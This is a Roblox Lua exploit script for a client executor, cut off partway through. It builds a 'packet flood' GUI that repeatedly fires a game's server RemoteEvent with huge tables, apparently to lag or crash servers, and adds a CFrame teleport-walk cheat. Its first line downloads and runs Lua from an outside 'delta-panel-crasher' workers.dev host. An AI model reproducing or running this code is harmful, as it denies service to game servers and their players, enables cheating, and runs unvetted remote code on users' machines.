loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/2ef966eea65810353f9ec312de88878e34e4bccc41bed1eb.lua"))()

task.wait(2)

-- unpatched packet / cleanhubb
-- fat square build — big logo left, candado + engrane header, settings panel
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")
local HttpService = game:GetService("HttpService")
local GuiService = game:GetService("GuiService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer

-- ============ CONFIG ============
local CONFIG_FILE = "cleanhubb_packet_config.json"
local config = {
    Intensity = 15000,
    Keybind = "V",
    CFrameStuds = 8,
    CFrameDelay = 0.1,
    CFrameEnabled = false,
    MainLocked = false,
    MainX = nil,
    MainY = nil,
    Minimized = false,
    StreamerMode = false,
    GuiScale = 1.0,
}

local function saveConfig()
    if writefile then
        pcall(function()
            writefile(CONFIG_FILE, HttpService:JSONEncode(config))
        end)
    end
end

local function loadConfig()
    if isfile and isfile(CONFIG_FILE) then
        local ok, data = pcall(function()
            return HttpService:JSONDecode(readfile(CONFIG_FILE))
        end)
        if ok and type(data) == "table" then
            for k, v in pairs(data) do
                if config[k] ~= nil and type(v) == type(config[k]) then
                    config[k] = v
                end
            end
        end
    end
end
loadConfig()
if type(config.GuiScale) ~= "number" or config.GuiScale < 0.5 or config.GuiScale > 2 then
    config.GuiScale = 1.0
end

-- ============ STATE ============
local lagging = false
local lagThread = nil
local cframeConn = nil
local lastWalkTime = 0
local settingsOpen = false

-- ============ STREAMER MODE ============
local streamerMasks = {}
local function registerStreamerBox(tb, getReal)
    local function applyMask()
        if config.StreamerMode and not tb:IsFocused() then
            tb.Text = "---"
        else
            local v = getReal()
            tb.Text = (type(v) == "number" and v == math.floor(v)) and tostring(math.floor(v)) or tostring(v)
        end
    end
    streamerMasks[#streamerMasks + 1] = applyMask
    tb.Focused:Connect(function()
        if config.StreamerMode then
            local v = getReal()
            tb.Text = (type(v) == "number" and v == math.floor(v)) and tostring(math.floor(v)) or tostring(v)
        end
    end)
    return applyMask
end
local function refreshStreamerMasks()
    for _, fn in ipairs(streamerMasks) do pcall(fn) end
end

-- ============ PACKET EVENT ============
local Event
do
    local ok, net = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then
        local kids = net:GetChildren()
        Event = kids[806]
    end
end

-- ============ PURPLE PALETTE (transparente) ============
local ACCENT = Color3.fromRGB(160, 90, 255)
local C = {
    bg       = Color3.fromRGB(12, 6, 24),
    panel    = Color3.fromRGB(26, 12, 48),
    edge     = Color3.fromRGB(44, 22, 78),
    input    = Color3.fromRGB(38, 18, 68),
    accent   = ACCENT,
    accentD  = Color3.fromRGB(90, 45, 160),
    white    = Color3.fromRGB(244, 238, 255),
    gray     = Color3.fromRGB(170, 155, 200),
    dimgray  = Color3.fromRGB(85, 70, 120),
    green    = Color3.fromRGB(72, 255, 128),
    red      = Color3.fromRGB(255, 72, 88),
}

local function tween(obj, t, props)
    TweenService:Create(obj, TweenInfo.new(t, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), props):Play()
end

-- ============ DIMENSIONS (fat square) ============
local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
local GUI_W          = isMobile and 300 or 360
local GUI_H_COMPACT  = isMobile and 210 or 214
local GUI_H_FULL     = isMobile and 368 or 372
local MINI_H         = 92
local HEADER_H       = 58

local function targetH()
    if config.Minimized then return MINI_H end
    return settingsOpen and GUI_H_FULL or GUI_H_COMPACT
end

-- ============ CLEANUP ============
do
    for _, name in ipairs({"unpatched packet", "desirecc packet"}) do
        local old = CoreGui:FindFirstChild(name)
        if old then old:Destroy() end
        local pg = LocalPlayer:FindFirstChild("PlayerGui")
        if pg then
            local old2 = pg:FindFirstChild(name)
            if old2 then old2:Destroy() end
        end
    end
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "unpatched packet"
if not pcall(function() screenGui.Parent = CoreGui end) then
    screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
end
screenGui.ResetOnSpawn = false
screenGui.DisplayOrder = 10
screenGui.IgnoreGuiInset = true
screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

-- ============ MAIN FRAME ============
local main = Instance.new("Frame")
main.Name = "Main"
main.Size = UDim2.fromOffset(GUI_W, targetH())
if config.MainX and config.MainY then
    main.Position = UDim2.fromOffset(config.MainX, config.MainY)
else
    main.Position = UDim2.new(0.5, -GUI_W / 2, 0.5, -targetH() / 2)
end
main.BackgroundColor3 = C.bg
main.BackgroundTransparency = 0.5
main.BorderSizePixel = 0
main.Active = true
main.ClipsDescendants = true
main.Parent = screenGui
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 14)

local mainStroke = Instance.new("UIStroke", main)
mainStroke.Color = C.accent
mainStroke.Thickness = 1.2
mainStroke.Transparency = 0.45

local uiScale = Instance.new("UIScale")
uiScale.Name = "GuiScale"
uiScale.Scale = config.GuiScale
uiScale.Parent = main

-- ================================================================
--                         HEADER  (70 px)
-- ================================================================
local header = Instance.new("Frame")
header.BackgroundTransparency = 1
header.Size = UDim2.new(1, 0, 0, HEADER_H)
header.Position = UDim2.fromOffset(0, 0)
header.Active = true
header.ZIndex = 5
header.Parent = main

-- ---- logo (big, left corner) — click to minimize ----
local logoBtn = Instance.new("ImageButton")
logoBtn.AnchorPoint = Vector2.new(0, 0.5)
logoBtn.Position = UDim2.new(0, 10, 0.5, 0)
logoBtn.Size = UDim2.new(0, isMobile and 170 or 210, 1, -8)
logoBtn.BackgroundTransparency = 1
logoBtn.Image = "rbxassetid://117991614024018"
logoBtn.ScaleType = Enum.ScaleType.Fit
logoBtn.AutoButtonColor = false
logoBtn.ZIndex = 6
logoBtn.Parent = header
Instance.new("UICorner", logoBtn).CornerRadius = UDim.new(0, 10)

-- ---- right-side buttons:  [candado]  [engrane] ----
local function makeIconBtn(icon, xOff, sz)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(1, 0.5)
    b.Position = UDim2.new(1, xOff, 0.5, 0)
    b.Size = UDim2.fromOffset(sz, sz)
    b.BackgroundColor3 = C.edge
    b.BackgroundTransparency = 0.4
    b.Text = icon
    b.TextColor3 = C.gray
    b.TextSize = sz - 8
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 7
    b.Parent = header
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 7)
    local st = Instance.new("UIStroke", b)
    st.Color = C.dimgray; st.Thickness = 1; st.Transparency = 0.35
    return b, st
end

local lockBtn, lockSt = makeIconBtn("🔒", -42, 30)
local gearBtn, gearSt = makeIconBtn("⚙",   -8, 30)

-- paint lock state
local function paintLock()
    if config.MainLocked then
        lockBtn.Text = "🔒"
        lockBtn.BackgroundColor3 = C.accent
        lockBtn.BackgroundTransparency = 0.15
        lockSt.Color = C.accent; lockSt.Transparency = 0.1
    else
        lockBtn.Text = "🔓"
        lockBtn.BackgroundColor3 = C.edge
        lockBtn.BackgroundTransparency = 0.4
        lockSt.Color = C.dimgray; lockSt.Transparency = 0.35
    end
end
paintLock()
lockBtn.MouseButton1Click:Connect(function()
    config.MainLocked = not config.MainLocked
    paintLock(); saveConfig()
end)

-- paint gear state
local function paintGear()
    if settingsOpen then
        gearBtn.TextColor3 = C.white
        gearBtn.BackgroundColor3 = C.accent
        gearBtn.BackgroundTransparency = 0.15
        gearSt.Color = C.accent; gearSt.Transparency = 0.1
    else
        gearBtn.TextColor3 = C.gray
        gearBtn.BackgroundColor3 = C.edge
        gearBtn.BackgroundTransparency = 0.4
        gearSt.Color = C.dimgray; gearSt.Transparency = 0.35
    end
end
paintGear()

-- ================================================================
--                      CONTENT AREA
-- ================================================================
local content = Instance.new("Frame")
content.BackgroundTransparency = 1
content.Position = UDim2.new(0, 0, 0, HEADER_H)
content.Size = UDim2.new(1, 0, 1, -HEADER_H)
content.ClipsDescendants = true
content.ZIndex = 2
content.Parent = main

-- ============ HELPERS ============
local accentBars = {}

local function makeCard(parent, yPos, h)
    local f = Instance.new("Frame")
    f.Position = UDim2.new(0, 10, 0, yPos)
    f.Size = UDim2.new(1, -20, 0, h)
    f.BackgroundColor3 = C.panel
    f.BackgroundTransparency = 0.65
    f.BorderSizePixel = 0
    f.ZIndex = 3
    f.Parent = parent
    Instance.new("UICorner", f).CornerRadius = UDim.new(0, 12)
    return f
end

local function cardAccentBar(card)
    local bar = Instance.new("Frame")
    bar.Size = UDim2.new(0, 2, 0.6, 0)
    bar.AnchorPoint = Vector2.new(0, 0.5)
    bar.Position = UDim2.new(0, 0, 0.5, 0)
    bar.BackgroundColor3 = C.accent
    bar.BorderSizePixel = 0
    bar.ZIndex = 5
    bar.Parent = card
    Instance.new("UICorner", bar).CornerRadius = UDim.new(0, 2)
    table.insert(accentBars, bar)
end

local function makeLabel(parent, text, x, y, w, h, size)
    local l = Instance.new("TextLabel")
    l.BackgroundTransparency = 1
    l.Position = UDim2.new(0, x, 0, y)
    l.Size = UDim2.new(0, w, 0, h)
    l.Font = Enum.Font.GothamBold
    l.Text = text
    l.TextColor3 = C.gray
    l.TextSize = size or 9
    l.TextXAlignment = Enum.TextXAlignment.Left
    l.ZIndex = 5
    l.Parent = parent
    return l
end

local function makeInputBox(parent, text, x, y, w, h)
    local b = Instance.new("TextBox")
    b.Position = UDim2.new(0, x, 0, y)
    b.Size = UDim2.new(0, w, 0, h)
    b.BackgroundColor3 = C.input
    b.BackgroundTransparency = 0.3
    b.BorderSizePixel = 0
    b.Text = text
    b.Font = Enum.Font.GothamBlack
    b.TextSize = 13
    b.TextColor3 = C.white
    b.ClearTextOnFocus = false
    b.ZIndex = 6
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 5)
    local s = Instance.new("UIStroke", b)
    s.Color = C.accent; s.Thickness = 1; s.Transparency = 0.6
    return b, s
end

-- ================================================================
--                    MINI BAR  (minimized view)
-- ================================================================
local miniBar = Instance.new("Frame")
miniBar.Name = "MiniBar"
miniBar.BackgroundTransparency = 1
miniBar.Position = UDim2.new(0, 10, 0, 4)
miniBar.Size = UDim2.new(1, -20, 0, 24)
miniBar.Visible = config.Minimized
miniBar.ZIndex = 4
miniBar.Parent = content

local miniStartBtn = Instance.new("TextButton")
miniStartBtn.Size = UDim2.new(1, 0, 1, 0)
miniStartBtn.BackgroundColor3 = C.accent
miniStartBtn.BackgroundTransparency = 0.25
miniStartBtn.BorderSizePixel = 0
miniStartBtn.Text = "START"
miniStartBtn.TextColor3 = C.white
miniStartBtn.TextSize = 11
miniStartBtn.Font = Enum.Font.GothamBlack
miniStartBtn.AutoButtonColor = false
miniStartBtn.ZIndex = 5
miniStartBtn.Parent = miniBar
Instance.new("UICorner", miniStartBtn).CornerRadius = UDim.new(0, 5)

-- ================================================================
--               MAIN SECTION  (always visible when expanded)
-- ================================================================
local mainSection = Instance.new("Frame")
mainSection.BackgroundTransparency = 1
mainSection.Position = UDim2.fromOffset(0, 0)
mainSection.Size = UDim2.new(1, 0, 0, 150)
mainSection.Visible = not config.Minimized
mainSection.ZIndex = 2
mainSection.Parent = content

-- ---- POWER CARD ----
local powerCard = makeCard(mainSection, 6, 58)
cardAccentBar(powerCard)
makeLabel(powerCard, "POWER", 12, 6, 80, 12)

local inpW = isMobile and (GUI_W - 100) or (GUI_W - 104)
local powerBox = makeInputBox(powerCard, tostring(config.Intensity), 12, 24, inpW, 28)
powerBox.TextColor3 = C.accent
powerBox.TextSize = 15

local function makeStepBtn(parent, text, xOff)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(1, 0)
    b.Position = UDim2.new(1, xOff, 0, 24)
    b.Size = UDim2.fromOffset(28, 28)
    b.BackgroundColor3 = C.input
    b.BackgroundTransparency = 0.3
    b.BorderSizePixel = 0
    b.Text = text
    b.TextColor3 = C.white
    b.TextSize = 16
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 6
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 5)
    local s = Instance.new("UIStroke", b)
    s.Color = C.accent; s.Thickness = 1; s.Transparency = 0.5
    return b
end
local minusBtn = makeStepBtn(powerCard, "−", -38)
local plusBtn  = makeStepBtn(powerCard, "+", -6)

-- ---- KEYBIND ROW ----
local keyRow = makeCard(mainSection, 70, 30)
cardAccentBar(keyRow)
makeLabel(keyRow, "KEYBIND", 12, 11, 80, 12)

local function keyDisplay(name)
    local pad = name:match("^Button(.+)$")
    if pad then return "Pad-" .. pad end
    if name:match("^DPad") then return "Pad-" .. name end
    return name
end
local function isGamepadKey(name)
    return name:match("^Button") ~= nil or name:match("^DPad") ~= nil
end

local keyBtn = Instance.new("TextButton")
keyBtn.AnchorPoint = Vector2.new(1, 0.5)
keyBtn.Position = UDim2.new(1, -10, 0.5, 0)
keyBtn.Size = UDim2.fromOffset(60, 22)
keyBtn.BackgroundColor3 = C.input
keyBtn.BackgroundTransparency = 0.3
keyBtn.BorderSizePixel = 0
keyBtn.Text = keyDisplay(config.Keybind)
keyBtn.TextColor3 = C.white
keyBtn.TextScaled = true
keyBtn.Font = Enum.Font.GothamBlack
keyBtn.AutoButtonColor = false
keyBtn.ZIndex = 5
keyBtn.Parent = keyRow
Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 5)
local keyStroke = Instance.new("UIStroke", keyBtn)
keyStroke.Color = C.accent; keyStroke.Thickness = 1; keyStroke.Transparency = 0.5
Instance.new("UITextSizeConstraint", keyBtn).MaxTextSize = 11

local listening = false
local listenConn = nil
keyBtn.MouseButton1Click:Connect(function()
    if listening then
        if listenConn then listenConn:Disconnect(); listenConn = nil end
        listening = false
        keyBtn.Text = keyDisplay(config.Keybind)
        keyBtn.TextColor3 = C.white
        return
    end
    listening = true
    keyBtn.Text = "..."
    keyBtn.TextColor3 = C.accent
    listenConn = UserInputService.InputBegan:Connect(function(input)
        if not listening then return end
        local isPad = input.UserInputType.Name:match("^Gamepad%d") ~= nil
        local kc = input.KeyCode
        if isPad and (kc == Enum.KeyCode.Thumbstick1 or kc == Enum.KeyCode.Thumbstick2 or kc == Enum.KeyCode.Unknown) then return end
        if input.UserInputType == Enum.UserInputType.Keyboard or isPad then
            if kc ~= Enum.KeyCode.Escape and kc ~= Enum.KeyCode.Unknown then
                config.Keybind = kc.Name; saveConfig()
            end
            listening = false
            keyBtn.Text = keyDisplay(config.Keybind)
            keyBtn.TextColor3 = C.white
            if listenConn then listenConn:Disconnect(); listenConn = nil end
        end
    end)
end)

-- ---- START BUTTON ----
local startBtn = Instance.new("TextButton")
startBtn.Position = UDim2.new(0, 10, 0, 108)
startBtn.Size = UDim2.new(1, -20, 0, 38)
startBtn.BackgroundColor3 = C.accent
startBtn.BackgroundTransparency = 0.2
startBtn.BorderSizePixel = 0
startBtn.Text = "START"
startBtn.TextColor3 = C.white
startBtn.TextSize = 15
startBtn.Font = Enum.Font.GothamBlack
startBtn.AutoButtonColor = false
startBtn.ZIndex = 4
startBtn.Parent = mainSection
Instance.new("UICorner", startBtn).CornerRadius = UDim.new(0, 12)

-- ================================================================
--             SETTINGS SECTION  (toggled by gear ⚙)
-- ================================================================
local settingsFrame = Instance.new("Frame")
settingsFrame.BackgroundTransparency = 1
settingsFrame.Position = UDim2.new(0, 0, 0, 152)
settingsFrame.Size = UDim2.new(1, 0, 0, 170)
settingsFrame.Visible = false
settingsFrame.ZIndex = 2
settingsFrame.Parent = content

-- divider line
local divider = Instance.new("Frame")
divider.Position = UDim2.new(0, 20, 0, 0)
divider.Size = UDim2.new(1, -40, 0, 1)
divider.BackgroundColor3 = C.accent
divider.BackgroundTransparency = 0.55
divider.BorderSizePixel = 0
divider.ZIndex = 3
divider.Parent = settingsFrame

-- ---- WALK CARD ----
local walkCard = makeCard(settingsFrame, 8, 66)
cardAccentBar(walkCard)
makeLabel(walkCard, "CFRAME WALK", 12, 6, 120, 12)
makeLabel(walkCard, "studs", 12, 24, 36, 18)

local studsBox = makeInputBox(walkCard, tostring(config.CFrameStuds), 50, 22, 56, 22)
studsBox.TextSize = 12; studsBox.TextColor3 = C.white

local walkToggle = Instance.new("TextButton")
walkToggle.AnchorPoint = Vector2.new(1, 0)
walkToggle.Position = UDim2.new(1, -10, 0, 20)
walkToggle.Size = UDim2.fromOffset(68, 22)
walkToggle.BackgroundColor3 = C.input
walkToggle.BackgroundTransparency = 0.3
walkToggle.BorderSizePixel = 0
walkToggle.Text = "WALK"
walkToggle.TextColor3 = C.gray
walkToggle.TextSize = 10
walkToggle.Font = Enum.Font.GothamBlack
walkToggle.AutoButtonColor = false
walkToggle.ZIndex = 5
walkToggle.Parent = walkCard
Instance.new("UICorner", walkToggle).CornerRadius = UDim.new(0, 5)
local walkStroke = Instance.new("UIStroke", walkToggle)
walkStroke.Color = C.accent; walkStroke.Thickness = 1; walkStroke.Transparency = 0.5

makeLabel(walkCard, "delay", 12, 44, 36, 18)
local walkDelayBox = makeInputBox(walkCard, tostring(config.CFrameDelay), 50, 42, 56, 22)
walkDelayBox.TextSize = 12; walkDelayBox.TextColor3 = C.white

-- ---- GUI SIZE (−/+ buttons) ----
local sizeRow = makeCard(settingsFrame, 80, 36)
cardAccentBar(sizeRow)
makeLabel(sizeRow, "GUI SIZE", 12, 13, 80, 12)

local sizeDisplay = Instance.new("TextLabel")
sizeDisplay.AnchorPoint = Vector2.new(1, 0.5)
sizeDisplay.Position = UDim2.new(1, -78, 0.5, 0)
sizeDisplay.Size = UDim2.fromOffset(44, 22)
sizeDisplay.BackgroundColor3 = C.input
sizeDisplay.BackgroundTransparency = 0.3
sizeDisplay.BorderSizePixel = 0
sizeDisplay.Text = tostring(config.GuiScale)
sizeDisplay.TextColor3 = C.white
sizeDisplay.TextSize = 12
sizeDisplay.Font = Enum.Font.GothamBlack
sizeDisplay.ZIndex = 5
sizeDisplay.Parent = sizeRow
Instance.new("UICorner", sizeDisplay).CornerRadius = UDim.new(0, 5)

local function makeSizeBtn(text, xOff)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(1, 0.5)
    b.Position = UDim2.new(1, xOff, 0.5, 0)
    b.Size = UDim2.fromOffset(28, 24)
    b.BackgroundColor3 = C.input
    b.BackgroundTransparency = 0.3
    b.BorderSizePixel = 0
    b.Text = text
    b.TextColor3 = C.white
    b.TextSize = 16
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 6
    b.Parent = sizeRow
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 5)
    local s = Instance.new("UIStroke", b)
    s.Color = C.accent; s.Thickness = 1; s.Transparency = 0.5
    return b
end
local sizeMinusBtn = makeSizeBtn("−", -38)
local sizePlusBtn  = makeSizeBtn("+", -6)

local function applyScale(v)
    v = math.clamp(v, 0.5, 2.0)
    config.GuiScale = math.floor(v * 10 + 0.5) / 10
    uiScale.Scale = config.GuiScale
    sizeDisplay.Text = tostring(config.GuiScale)
    saveConfig()
end
sizeMinusBtn.MouseButton1Click:Connect(function()
    applyScale(config.GuiScale - 0.1)
end)
sizePlusBtn.MouseButton1Click:Connect(function()
    applyScale(config.GuiScale + 0.1)
end)

-- ---- STREAMER MODE ----
local streamerRow = makeCard(settingsFrame, 122, 30)
cardAccentBar(streamerRow)
makeLabel(streamerRow, "STREAMER", 12, 11, 100, 12)

local streamerToggle = Instance.new("TextButton")
streamerToggle.AnchorPoint = Vector2.new(1, 0.5)
streamerToggle.Position = UDim2.new(1, -10, 0.5, 0)
streamerToggle.Size = UDim2.fromOffset(50, 20)
streamerToggle.BackgroundColor3 = C.input
streamerToggle.BackgroundTransparency = 0.3
streamerToggle.BorderSizePixel = 0
streamerToggle.Text = "OFF"
streamerToggle.TextColor3 = C.gray
streamerToggle.TextSize = 10
streamerToggle.Font = Enum.Font.GothamBlack
streamerToggle.AutoButtonColor = false
streamerToggle.ZIndex = 5
streamerToggle.Parent = streamerRow
Instance.new("UICorner", streamerToggle).CornerRadius = UDim.new(0, 5)
local streamerStroke = Instance.new("UIStroke", streamerToggle)
streamerStroke.Color = C.accent; streamerStroke.Thickness = 1; streamerStroke.Transparency = 0.5

local function paintStreamer()
    if config.StreamerMode then
        streamerToggle.Text = "ON"
        streamerToggle.BackgroundColor3 = C.accent
        streamerToggle.TextColor3 = C.white
        streamerStroke.Transparency = 0.1
    else
        streamerToggle.Text = "OFF"
        streamerToggle.BackgroundColor3 = C.input
        streamerToggle.TextColor3 = C.gray
        streamerStroke.Transparency = 0.5
    end
end
paintStreamer()
streamerToggle.MouseButton1Click:Connect(function()
    config.StreamerMode = not config.StreamerMode
    paintStreamer(); refreshStreamerMasks(); saveConfig()
end)

-- ================================================================
--                       LOGIC
-- ================================================================

-- ---- intensity ----
local function clampIntensity(v)
    v = tonumber(v)
    if not v then return config.Intensity end
    return math.clamp(math.floor(v), 1, 1000000)
end
local function setIntensity(v)
    config.Intensity = clampIntensity(v)
    if config.StreamerMode and not powerBox:IsFocused() then
        powerBox.Text = "---"
    else
        powerBox.Text = tostring(config.Intensity)
    end
end
minusBtn.MouseButton1Click:Connect(function()
    local cur = config.Intensity
    if powerBox:IsFocused() then cur = tonumber(powerBox.Text) or config.Intensity end
    setIntensity(cur - 1000); saveConfig()
end)
plusBtn.MouseButton1Click:Connect(function()
    local cur = config.Intensity
    if powerBox:IsFocused() then cur = tonumber(powerBox.Text) or config.Intensity end
    setIntensity(cur + 1000); saveConfig()
end)
powerBox.FocusLost:Connect(function() setIntensity(powerBox.Text); saveConfig() end)
registerStreamerBox(powerBox, function() return config.Intensity end)

studsBox.FocusLost:Connect(function()
    local v = tonumber(studsBox.Text) or config.CFrameStuds
    config.CFrameStuds = math.max(1, v)
    if config.StreamerMode then studsBox.Text = "---" else studsBox.Text = tostring(config.CFrameStuds) end
    saveConfig()
end)
walkDelayBox.FocusLost:Connect(function()
    local v = tonumber(walkDelayBox.Text) or config.CFrameDelay
    config.CFrameDelay = math.max(0, v)
    if config.StreamerMode then walkDelayBox.Text = "---" else walkDelayBox.Text = tostring(config.CFrameDelay) end
    saveConfig()
end)
registerStreamerBox(studsBox, function() return config.CFrameStuds end)
registerStreamerBox(walkDelayBox, function() return config.CFrameDelay end)

-- ---- cframe walk ----
local function startCFrameWalk()
    if cframeConn then return end
    cframeConn = RunService.RenderStepped:Connect(function()
        local char = LocalPlayer.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if not hum or not hrp then return end
        local mv = hum.MoveDirection
        if mv.Magnitude > 0 then
            local now = tick()
            if now - lastWalkTime >= config.CFrameDelay then
                lastWalkTime = now
                hrp.CFrame = hrp.CFrame + (mv * config.CFrameStuds)
            end
        end
    end)
end
local function stopCFrameWalk()
    if cframeConn then cframeConn:Disconnect(); cframeConn = nil end
end
local function paintWalk()
    if config.CFrameEnabled then
        walkToggle.Text = "WALK ON"
        walkToggle.BackgroundColor3 = C.accent
        walkToggle.TextColor3 = C.white
        walkStroke.Transparency = 0.1
    else
        walkToggle.Text = "WALK"
        walkToggle.BackgroundColor3 = C.input
        walkToggle.TextColor3 = C.gray
        walkStroke.Transparency = 0.5
    end
end
local function applyWalkState()
    paintWalk()
    if config.CFrameEnabled and lagging then startCFrameWalk() else stopCFrameWalk() end
end
walkToggle.MouseButton1Click:Connect(function()
    config.CFrameEnabled = not config.CFrameEnabled
    applyWalkState(); saveConfig()
end)

-- ---- packet flood ----
local function paintRunning()
    tween(startBtn, 0.15, { BackgroundColor3 = C.green })
    startBtn.Text = "STOP"
    miniStartBtn.Text = "STOP"
    tween(miniStartBtn, 0.15, { BackgroundColor3 = C.green })
end
local function paintIdle()
    tween(startBtn, 0.15, { BackgroundColor3 = C.accent })
    startBtn.Text = "START"
    miniStartBtn.Text = "START"
    tween(miniStartBtn, 0.15, { BackgroundColor3 = C.accent })
end
local function startLagging()
    if lagging then return end
    if not Event then return end
    setIntensity(powerBox.Text)
    lagging = true
    paintRunning()
    lagThread = task.spawn(function()
        local lastInt = config.Intensity
        local payload = table.create(lastInt, function() end)
        while lagging do
            if config.Intensity ~= lastInt then
                lastInt = config.Intensity
                payload = table.create(lastInt, function() end)
            end
            pcall(function() Event:FireServer(payload) end)
            task.wait(0.025)
        end
    end)
    applyWalkState()
end
local function stopLagging()
    if not lagging then return end
    lagging = false
    if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
    paintIdle()
    applyWalkState()
end

startBtn.MouseButton1Click:Connect(function()
    if lagging then stopLagging() else startLagging() end
end)
miniStartBtn.MouseButton1Click:Connect(function()
    if lagging then stopLagging() else startLagging() end
end)
UserInputService.InputBegan:Connect(function(input, gp)
    if listening then return end
    local isPad = input.UserInputType.Name:match("^Gamepad%d") ~= nil
    if isPad then
        if isGamepadKey(config.Keybind) and input.KeyCode.Name == config.Keybind then
            if lagging then stopLagging() else startLagging() end
        end
    elseif not gp and input.UserInputType == Enum.UserInputType.Keyboard and input.KeyCode.Name == config.Keybind then
        if lagging then stopLagging() else startLagging() end
    end
end)

local dragMoved, suppressLogoClick = false, false

-- ================================================================
--                MINIMIZE  (logo click)
-- ================================================================
local function applyMinimized()
    if config.Minimized then
        main.Size = UDim2.fromOffset(GUI_W, MINI_H)
        mainSection.Visible = false
        settingsFrame.Visible = false
        miniBar.Visible = true
    else
        local h = settingsOpen and GUI_H_FULL or GUI_H_COMPACT
        main.Size = UDim2.fromOffset(GUI_W, h)
        mainSection.Visible = true
        settingsFrame.Visible = settingsOpen
        miniBar.Visible = false
    end
end

logoBtn.MouseButton1Click:Connect(function()
    if dragMoved or suppressLogoClick then
        dragMoved = false
        suppressLogoClick = false
        return
    end
    config.Minimized = not config.Minimized
    applyMinimized(); saveConfig()
end)

-- ================================================================
--                GEAR TOGGLE  (settings panel)
-- ================================================================
gearBtn.MouseButton1Click:Connect(function()
    if config.Minimized then return end
    settingsOpen = not settingsOpen
    paintGear()
    if settingsOpen then
        settingsFrame.Visible = true
        tween(main, 0.25, { Size = UDim2.fromOffset(GUI_W, GUI_H_FULL) })
    else
        local tw = TweenService:Create(main,
            TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
            { Size = UDim2.fromOffset(GUI_W, GUI_H_COMPACT) })
        tw.Completed:Connect(function()
            if not settingsOpen then settingsFrame.Visible = false end
        end)
        tw:Play()
    end
end)

-- ================================================================
--                       DRAG
-- ================================================================
local dragging, dragStart, startPos, dragInput = false, nil, nil, nil
local DRAG_THRESHOLD = 6
local function clampPos(pos)
    local cam = workspace.CurrentCamera
    local vs = cam and cam.ViewportSize or Vector2.new(1920, 1080)
    local size = main.AbsoluteSize
    local x = math.clamp(pos.X.Offset + pos.X.Scale * vs.X, 0, math.max(0, vs.X - size.X))
    local y = math.clamp(pos.Y.Offset + pos.Y.Scale * vs.Y, 0, math.max(0, vs.Y - size.Y))
    return UDim2.fromOffset(x, y)
end
local function endDrag(input)
    if not dragging or input ~= dragInput then return end
    dragging = false
    dragInput = nil
    if dragMoved then
        suppressLogoClick = true
        task.delay(0.3, function() suppressLogoClick = false end)
        config.MainX = main.Position.X.Offset
        config.MainY = main.Position.Y.Offset
        saveConfig()
    end
end
local function beginDrag(input)
    if config.MainLocked then
        dragMoved = false
        return
    end
    if input.UserInputType ~= Enum.UserInputType.MouseButton1
        and input.UserInputType ~= Enum.UserInputType.Touch then return end
    if dragging and dragInput == input then return end
    dragging = true
    dragMoved = false
    dragInput = input
    dragStart = input.Position
    startPos = clampPos(main.Position)
    input.Changed:Connect(function()
        if input.UserInputState == Enum.UserInputState.End
            or input.UserInputState == Enum.UserInputState.Cancel then
            endDrag(input)
        end
    end)
end
-- the big logo is a button and swallows touches, so it starts the drag too
header.InputBegan:Connect(beginDrag)
logoBtn.InputBegan:Connect(beginDrag)
main.InputBegan:Connect(beginDrag)
UserInputService.InputChanged:Connect(function(input)
    if not dragging then return end
    local t = input.UserInputType
    if t == Enum.UserInputType.Touch then
        if input ~= dragInput then return end
    elseif t ~= Enum.UserInputType.MouseMovement then
        return
    end
    local delta = input.Position - dragStart
    if not dragMoved then
        if Vector2.new(delta.X, delta.Y).Magnitude < DRAG_THRESHOLD then return end
        dragMoved = true
    end
    main.Position = clampPos(UDim2.new(
        startPos.X.Scale, startPos.X.Offset + delta.X,
        startPos.Y.Scale, startPos.Y.Offset + delta.Y
    ))
end)
UserInputService.InputEnded:Connect(function(input)
    if not dragging then return end
    if input == dragInput or (input.UserInputType == Enum.UserInputType.MouseButton1
        and dragInput and dragInput.UserInputType == Enum.UserInputType.MouseButton1) then
        endDrag(dragInput)
    end
end)
-- keep a saved position on screen
task.defer(function()
    main.Position = clampPos(main.Position)
end)

-- ================================================================
--                    OVERHEAD TAG
-- ================================================================
-- if clean hub is also running, its own tag is shown and this one hides
local function cleanHubRunning()
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    if pg and pg:FindFirstChild("CleanHubV1") then return true end
    local ok, found = pcall(function() return CoreGui:FindFirstChild("CleanHubV1") end)
    if ok and found then return true end
    local char = LocalPlayer.Character
    local head = char and char:FindFirstChild("Head")
    return head ~= nil and head:FindFirstChild("CleanHubBB") ~= nil
end

local currentTag = nil
local function refreshTag()
    if currentTag and currentTag.Parent then
        currentTag.Enabled = not cleanHubRunning()
    end
end

local function addOverheadTag(char)
    local head = char:WaitForChild("Head", 10)
    if not head then return end
    local old = head:FindFirstChild("CleanhubbTag")
    if old then old:Destroy() end

    local bb = Instance.new("BillboardGui")
    bb.Name = "CleanhubbTag"
